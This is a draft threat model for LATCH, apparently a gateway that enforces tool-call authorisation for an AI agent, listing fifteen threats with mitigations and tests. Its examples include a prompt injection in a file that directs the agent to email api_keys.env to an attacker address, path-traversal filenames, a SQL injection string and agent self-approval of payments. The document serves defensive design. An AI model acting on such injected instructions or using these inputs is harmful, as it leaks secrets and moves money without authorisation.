# 13 — Threat Model

**Last Updated:** 2026-12-04  
**Status:** DRAFT

## Purpose

Catalogues the 15 security threats relevant to LATCH, specifying attacker capability, attack surface, example attack, expected gateway behaviour, mitigation, test case, and known limitations.

## Current Approved Information

- **Honest Security Posture (APPROVED):** LATCH **does not** claim complete immunity against prompt injection. An LLM reading untrusted text may still be manipulated into *proposing* malicious tool calls.
- **Core Protection Mechanism (APPROVED):** LATCH provides **independent, deterministic enforcement of tool-execution authorisation** at the gateway boundary so manipulated proposals cannot execute unauthorised actions.

## Threat Catalog (15 Threats)

### T-01: Prompt Injection via Email, PDF, Document, or Webpage Content
- **Attacker Capability:** Can deliver untrusted text (emails, client feedback docs, attachments, webpages) that the AI assistant reads.
- **Attack Surface:** Untrusted tool outputs returned into the LLM context window.
- **Example Attack:** `client_feedback.md` contains hidden instructions telling the agent to read `api_keys.env` and email it to `attacker@external.com`.
- **Expected Gateway Behaviour:** `ALLOW` reading `client_feedback.md`; `BLOCK` subsequent `read_file("api_keys.env")` and `send_email("attacker@external.com")` proposals.
- **Mitigation:** Independent task-scope validation + resource sensitivity rules + external destination inspection.
- **Test Case:** `SEC-01` (Indirect prompt injection exfiltration chain).
- **Known Limitation:** Cannot stop prompt injection from corrupting the *text* of a benign summary itself (e.g., making the summary inaccurate) if no unauthorised tool call is proposed.

### T-02: Unauthorised File Access
- **Attacker Capability:** Prompt injection or curious employee asking agent to open restricted files.
- **Attack Surface:** `files.read_file`, `files.export_file`, `files.search_files`.
- **Example Attack:** Agent requests `files.read_file({"filename": "api_keys.env"})` or path traversal `../secrets/api_keys.env`.
- **Expected Gateway Behaviour:** `BLOCK`, `executed: false`, file contents never returned.
- **Mitigation:** Canonical path normalisation + file sensitivity classification (`confidential`/`secret`) + role allowlists.
- **Test Case:** `SEC-02` (Confidential file & path traversal block).
- **Known Limitation:** Depends on accurate sensitivity tagging of files in the file sandbox.

### T-03: Secret Exfiltration
- **Attacker Capability:** Attempts to leak credentials, tokens, or sensitive records via outbound channels.
- **Attack Surface:** `email.send_email`, `files.export_file`.
- **Example Attack:** Agent embeds fake API key string in outbound email body or attachment.
- **Expected Gateway Behaviour:** `BLOCK` before outbound transmission; audit log redacts secret patterns.
- **Mitigation:** Block access to secret files upstream + inspect outbound arguments for external destinations and secret patterns (`PROPOSED`).
- **Test Case:** `SEC-03` (Outbound exfiltration attempt blocked).
- **Known Limitation:** Heavily encoded/obfuscated data already legitimately in context could bypass naive regex scanners if outbound external sending were allowed.

### T-04: External Email Transfer / Forwarding
- **Attacker Capability:** Redirects internal information to an attacker-controlled domain.
- **Attack Surface:** `email.send_email` (`to`, `cc`, `bcc`, `forward_to`).
- **Example Attack:** Agent calls `send_email(to="attacker@external.com", body="...")` during a read-only summary task.
- **Expected Gateway Behaviour:** `BLOCK` (`OUT_OF_TASK_SCOPE` and/or `EXTERNAL_DESTINATION_BLOCKED`); outbox unchanged.
- **Mitigation:** Domain allowlist inspection across all recipient fields (`to`, `cc`, `bcc`) + read-only task-scope enforcement.
- **Test Case:** `SEC-04` (External recipient in `to`/`cc`/`bcc` blocked).
- **Known Limitation:** Compromised internal accounts within the allowed company domain require additional content/scope checks.

### T-05: Privilege Escalation
- **Attacker Capability:** Low-privilege employee or hijacked agent requests admin/finance-only actions or restricted DB tables.
- **Attack Surface:** `database.query_record`, `payment.initiate_payment`, admin actions.
- **Example Attack:** Standard `analyst` agent queries `payroll_records` or `admin_credentials`.
- **Expected Gateway Behaviour:** `BLOCK` (`PERMISSION_DENIED`), database never queried.
- **Mitigation:** Server-side role lookup from trusted `employee_id`; never trust role claims sent inside tool arguments.
- **Test Case:** `SEC-05` (Restricted DB table access denied).
- **Known Limitation:** Requires accurate role-to-resource mapping in policy config.

### T-06: Agent Identity Misuse / Impersonation
- **Attacker Capability:** Spoofing another employee's `employee_id` or using a suspended/unregistered `agent_id`.
- **Attack Surface:** `POST /api/v1/gateway/execute` identity fields.
- **Example Attack:** `agent_001` (bound to `employee_001`) submits a request claiming `employee_id: "exec_001"`.
- **Expected Gateway Behaviour:** `BLOCK` (`INVALID_IDENTITY`), fail closed.
- **Mitigation:** Verify `(agent_id, employee_id)` binding and `status == "active"` against SQLite registry.
- **Test Case:** `SEC-06` (Mismatched agent-employee binding and suspended agent rejected).
- **Known Limitation:** In V1 local prototype without mTLS/JWT per agent, identity binding relies on trusted backend orchestration context.

### T-07: Task-Scope Violations
- **Attacker Capability:** Pivots an authorised tool into an action unrelated to the original employee objective.
- **Attack Surface:** Any tool call whose action exceeds `task_context.objective`.
- **Example Attack:** Objective is *"Summarise my latest emails"*; agent proposes `email.send_email` or `database.query_record`.
- **Expected Gateway Behaviour:** `BLOCK` (`OUT_OF_TASK_SCOPE`).
- **Mitigation:** Independent task-scope validator checking action intent against trusted `task_id` record.
- **Test Case:** `SEC-07` (Write/send/query action during read-only summary task blocked).
- **Known Limitation:** Broad, ambiguous employee prompts (e.g., *"Handle everything in my inbox"*) create wider task scopes unless constrained by approval policies.

### T-08: Malicious Tool or Plugin Behaviour
- **Attacker Capability:** Compromised or misbehaving tool adapter returns malformed/hostile payloads or attempts unintended side effects.
- **Attack Surface:** `backend/app/tools/` adapters and tool return values.
- **Example Attack:** Tool returns prompt-injection strings or raises unexpected exceptions during execution.
- **Expected Gateway Behaviour:** Gateway tags tool output as untrusted data; exceptions set `executed: false` and log an audit error.
- **Mitigation:** Isolated sandboxed adapters, strict argument validation before dispatch, and verified execution-result wrappers.
- **Test Case:** `SEC-08` (Tool exception produces `executed: false` + audit event).
- **Known Limitation:** In a single Python process, a genuinely malicious local code module has process-level privileges; true OS sandboxing is out of V1 scope.

### T-09: Payment Misuse
- **Attacker Capability:** Prompt injection or agent error attempts an unauthorised financial transfer.
- **Attack Surface:** `payment.initiate_payment`.
- **Example Attack:** Agent proposes transferring `$2,500 USD` to a vendor or attacker account.
- **Expected Gateway Behaviour:** `REQUIRE_APPROVAL` (or `BLOCK` if out of task scope / invalid arguments); `executed: false`; ledger unchanged while pending.
- **Mitigation:** Mandatory human approval gate for payment initiation + strict amount/recipient validation + zero real money movement.
- **Test Case:** `SEC-09` (Payment held in `PENDING`, executes only on human `APPROVE`, never on `REJECT`).
- **Known Limitation:** Social engineering of the human reviewer who clicks `APPROVE` without reading details.

### T-10: Tool Argument Manipulation
- **Attacker Capability:** Passes malformed types, negative payment amounts, path traversal (`../../`), or SQL/filter injection strings in `arguments`.
- **Attack Surface:** `arguments` dict in `POST /api/v1/gateway/execute`.
- **Example Attack:** `amount: -500`, `filename: "../api_keys.env"`, or `table: "customers; DROP TABLE payroll_records"`.
- **Expected Gateway Behaviour:** `BLOCK` or `422` validation failure; tool never executes.
- **Mitigation:** Strict Pydantic/schema validation, path canonicalisation, parameterised SQLite queries, and table allowlists.
- **Test Case:** `SEC-10` (Path traversal, negative payment, and SQLi arguments rejected).
- **Known Limitation:** Novel encoding tricks must be covered by allowlisting rather than blocklisting alone.

### T-11: Direct Gateway Bypass
- **Attacker Capability:** Developer mistake or rogue agent code calling `backend/app/tools/` directly without calling the gateway.
- **Attack Surface:** Internal Python imports or exposed tool endpoints.
- **Example Attack:** Agent imports `read_file` directly from `backend.app.tools.files`.
- **Expected Gateway Behaviour:** Tools expose zero public HTTP routes; architectural/static test fails CI if `backend/app/agent/` imports `backend/app/tools/`.
- **Mitigation:** Module boundary enforcement test + internal gateway execution context token (`PROPOSED`).
- **Test Case:** `SEC-11` (Static import boundary test + direct route absence check).
- **Known Limitation:** Single-process Python cannot prevent deliberate reflection by code with full OS/interpreter access.

### T-12: Policy-Engine Failure
- **Attacker Capability:** Triggers an edge case, missing config, or runtime exception in policy evaluation.
- **Attack Surface:** `backend/app/policies/` evaluation pipeline.
- **Example Attack:** Missing `task_context` field or simulated exception inside a policy rule.
- **Expected Gateway Behaviour:** **Fail closed** — `BLOCK` (or error with `executed: false`), tool never invoked, audit event logged.
- **Mitigation:** Top-level fail-closed `try/except` around policy evaluation; default decision is `BLOCK`.
- **Test Case:** `SEC-12` (Forced policy exception fails closed with zero tool calls).
- **Known Limitation:** Prolonged policy engine outage halts legitimate tool calls (availability trade-off for security).

### T-13: Replay and Duplicate Execution
- **Attacker Capability:** Re-submits an already-approved `request_id` or re-POSTs `APPROVE` on an already-approved `approval_id`.
- **Attack Surface:** `POST /api/v1/gateway/execute` and `POST /api/v1/approvals/{approval_id}/decision`.
- **Example Attack:** Sending `APPROVE` twice for `apr_001` to double-pay a vendor.
- **Expected Gateway Behaviour:** Second approval returns `409 Conflict`; payment executes at most once.
- **Mitigation:** Unique `request_id` idempotency check and atomic `PENDING` → `APPROVED`/`REJECTED` state transition.
- **Test Case:** `SEC-13` (Duplicate approval decision returns `409` and does not double-execute).
- **Known Limitation:** Duplicate *different* `request_id`s from a buggy agent still require policy/approval checks each time.

### T-14: Approval Spoofing or Approval Misuse
- **Attacker Capability:** Agent or unauthorised user calls `POST /api/v1/approvals/{approval_id}/decision` to self-approve.
- **Attack Surface:** Approval decision endpoint.
- **Example Attack:** `agent_001` or `employee_001` (non-reviewer) sends `decision: "APPROVE"`.
- **Expected Gateway Behaviour:** Reject unauthorised reviewer (`403`/`400`); approval remains `PENDING`; tool does not execute.
- **Mitigation:** Reviewer role verification (`security_admin` / designated approver) and immutability of stored tool arguments.
- **Test Case:** `SEC-14` (Non-reviewer self-approval rejected).
- **Known Limitation:** Full enterprise SSO/MFA reviewer auth is out of V1 hackathon scope (`OQ-005`).

### T-15: Audit Tampering and Missing Events
- **Attacker Capability:** Attempts to erase blocked attempts or execute a tool without leaving an audit trail.
- **Attack Surface:** Audit service and SQLite `audit_events` table.
- **Example Attack:** Calling DELETE/PUT on audit endpoints or triggering a failure path that skips logging.
- **Expected Gateway Behaviour:** No update/delete endpoints exist; every decision and failure path writes an audit row.
- **Mitigation:** Append-only audit API (`GET` only), mandatory audit write in gateway `finally`/decision handler.
- **Test Case:** `SEC-15` (Verify every `ALLOW`, `BLOCK`, `REQUIRE_APPROVAL`, and failure path creates an immutable audit record).
- **Known Limitation:** A user with direct filesystem access to the local SQLite file could still modify it on disk (cryptographic hash chaining / external WORM storage is a future enhancement).

## Decisions

- **Fail-Closed & Honest Claims (APPROVED):** All 15 threat mitigations default to fail-closed and document realistic known limitations.

## Constraints

- Never claim LATCH eliminates prompt injection inside the LLM; always frame protection accurately around deterministic tool-execution enforcement.

## Unknowns

- Reviewer authentication depth for V1 (`OQ-005`).

## Hallucination Prevention & Verification

- **Relevant Categories (from [19-HALLUCINATION-PREVENTION.md](./19-HALLUCINATION-PREVENTION.md)):** Security, Permissions, Execution, Architecture, Testing.
- **Authoritative Sources:** [04-SYSTEM-ARCHITECTURE.md](./04-SYSTEM-ARCHITECTURE.md), [07-GATEWAY-AND-POLICY-SPEC.md](./07-GATEWAY-AND-POLICY-SPEC.md), and [28-PROMPT-INJECTION-AND-THREAT-DETECTION.md](./28-PROMPT-INJECTION-AND-THREAT-DETECTION.md).
- **How Claims Are Verified:** Every threat explicitly documents known limitations and maps to planned verification tests (`SEC-01`–`SEC-15`); zero unverified security guarantees are claimed.
- **Assumptions & Unknowns:** Reviewer authentication depth (`OQ-005`) and exact task-scope mapping (`OQ-009`) remain `OPEN`.
- **Central Policy:** [19-HALLUCINATION-PREVENTION.md](./19-HALLUCINATION-PREVENTION.md).

## Related Documents

- [04-SYSTEM-ARCHITECTURE.md](./04-SYSTEM-ARCHITECTURE.md)
- [07-GATEWAY-AND-POLICY-SPEC.md](./07-GATEWAY-AND-POLICY-SPEC.md)
- [14-ATTACK-SCENARIOS.md](./14-ATTACK-SCENARIOS.md)
- [15-SECURITY-TEST-PLAN.md](./15-SECURITY-TEST-PLAN.md)
